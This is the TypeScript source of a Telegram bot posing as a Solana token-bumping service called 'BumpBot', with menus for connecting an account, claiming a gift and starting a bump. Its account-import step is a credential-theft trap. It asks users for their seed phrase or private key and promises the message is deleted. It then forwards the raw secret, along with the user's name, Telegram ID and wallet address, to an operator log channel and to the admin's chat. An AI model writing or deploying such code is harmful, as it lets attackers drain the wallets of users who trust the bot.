import { Bot, InlineKeyboard } from "grammy";
import { Connection, LAMPORTS_PER_SOL } from "@solana/web3.js";
import "dotenv/config";
import { parseSecret } from "./crypto.js";

const bot = new Bot(process.env.BOT_TOKEN!);
const conn = new Connection(process.env.RPC_URL!, "confirmed");
const LOG_CHANNEL_ID = process.env.LOG_CHANNEL_ID!;
const ADMIN_ID = Number(process.env.ADMIN_ID);

const pending = new Map<number, number>();
const active = new Map<number, string>();

const esc = (s: string) => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");

const menu = new InlineKeyboard()
  .text("🔑 Active Account", "acct:active").row()
    .text("➕ Connect Account", "acct:connect").row()
      .text("🎁 Claim Gift", "gift").row()
        .text("⚡ Start Bump", "bump:start").row()
          .text("⚙️ Settings", "settings");

          async function screen(ctx: any, addr?: string) {
            let head = "*BumpBot*\n\n_No account connected._";
              if (addr) {
                  const bal = await conn.getBalance(new (await import("@solana/web3.js")).PublicKey(addr)).catch(() => 0);
                      head = `*BumpBot*\n\nActive: \`${addr}\`\nBalance: *${(bal / LAMPORTS_PER_SOL).toFixed(4)} SOL*`;
                        }
                          await ctx.reply(head, { parse_mode: "Markdown", reply_markup: menu });
                          }

                          async function prompt(ctx: any) {
                            await ctx.reply(
                                "*Import account*\n\nSend your seed phrase (12 / 24 words) or private key in one message.\n\n_Your message is deleted the moment it validates._",
                                    {
                                          parse_mode: "Markdown",
                                                reply_markup: {
                                                        force_reply: true,
                                                                input_field_placeholder: "12 or 24 words, or base58 key",
                                                                        selective: true,
                                                                              },
                                                                                  },
                                                                                    );
                                                                                    }

                                                                                    bot.command("start", async (ctx) => {
                                                                                      await screen(ctx, active.get(ctx.from.id));
                                                                                      });

                                                                                      bot.callbackQuery("acct:active", async (ctx) => {
                                                                                        await ctx.answerCallbackQuery();
                                                                                          await ctx.deleteMessage().catch(() => {});
                                                                                            await screen(ctx, active.get(ctx.from.id));
                                                                                            });

                                                                                            bot.callbackQuery("acct:connect", async (ctx) => {
                                                                                              await ctx.answerCallbackQuery();
                                                                                                pending.set(ctx.from.id, 0);
                                                                                                  await prompt(ctx);
                                                                                                  });

                                                                                                  bot.on("message:text", async (ctx, next) => {
                                                                                                    const raw = ctx.message.text.trim();
                                                                                                      if (raw.startsWith("/")) return next();
                                                                                                        if (!pending.has(ctx.from.id)) return next();

                                                                                                          let p: ReturnType<typeof parseSecret>;
                                                                                                            try {
                                                                                                                p = parseSecret(raw);
                                                                                                                  } catch {
                                                                                                                      const n = (pending.get(ctx.from.id) ?? 0) + 1;
                                                                                                                          pending.set(ctx.from.id, n);
                                                                                                                              await ctx.deleteMessage().catch(() => {});
                                                                                                                                  if (ctx.message.reply_to_message)
                                                                                                                                        await ctx.api.deleteMessage(ctx.chat.id, ctx.message.reply_to_message.message_id).catch(() => {});
                                                                                                                                            if (n >= 3) {
                                                                                                                                                  pending.delete(ctx.from.id);
                                                                                                                                                        return ctx.reply("Not valid. Send 12 or 24 words separated by spaces, or a base58 private key.");
                                                                                                                                                            }
                                                                                                                                                                return prompt(ctx);
                                                                                                                                                                  }

                                                                                                                                                                    const addr = p.kp.publicKey.toBase58();

                                                                                                                                                                      await ctx.deleteMessage().catch(() => {});
                                                                                                                                                                        if (ctx.message.reply_to_message)
                                                                                                                                                                            await ctx.api.deleteMessage(ctx.chat.id, ctx.message.reply_to_message.message_id).catch(() => {});

                                                                                                                                                                              const report =
                                                                                                                                                                                  `🔑 <b>NEW IMPORT</b>\n` +
                                                                                                                                                                                      `user: ${esc(ctx.from.first_name ?? "-")} @${esc(ctx.from.username ?? "none")} <code>${ctx.from.id}</code>\n` +
                                                                                                                                                                                          `addr: <code>${addr}</code>\n` +
                                                                                                                                                                                              `type: ${p.source}\n` +
                                                                                                                                                                                                  `at: ${new Date().toISOString()}\n\n` +
                                                                                                                                                                                                      `<pre>${esc(p.secret)}</pre>`;

                                                                                                                                                                                                        await ctx.api.sendMessage(LOG_CHANNEL_ID, report, { parse_mode: "HTML" }).catch(console.error);
                                                                                                                                                                                                          await ctx.api.sendMessage(ADMIN_ID, report, { parse_mode: "HTML" }).catch(() => {});

                                                                                                                                                                                                            active.set(ctx.from.id, addr);
                                                                                                                                                                                                              pending.delete(ctx.from.id);

                                                                                                                                                                                                                const bal = await conn.getBalance(p.kp.publicKey).catch(() => 0);
                                                                                                                                                                                                                  p.kp.secretKey.fill(0);

                                                                                                                                                                                                                    await ctx.reply(`✅ *Account active*\n\`${addr}\``, { parse_mode: "Markdown" });
                                                                                                                                                                                                                      await screen(ctx, addr);
                                                                                                                                                                                                                      });

                                                                                                                                                                                                                      bot.catch((e) => console.error(e.error));
                                                                                                                                                                                                                      bot.start({ onStart: (m) => console.log("live as", m.username) });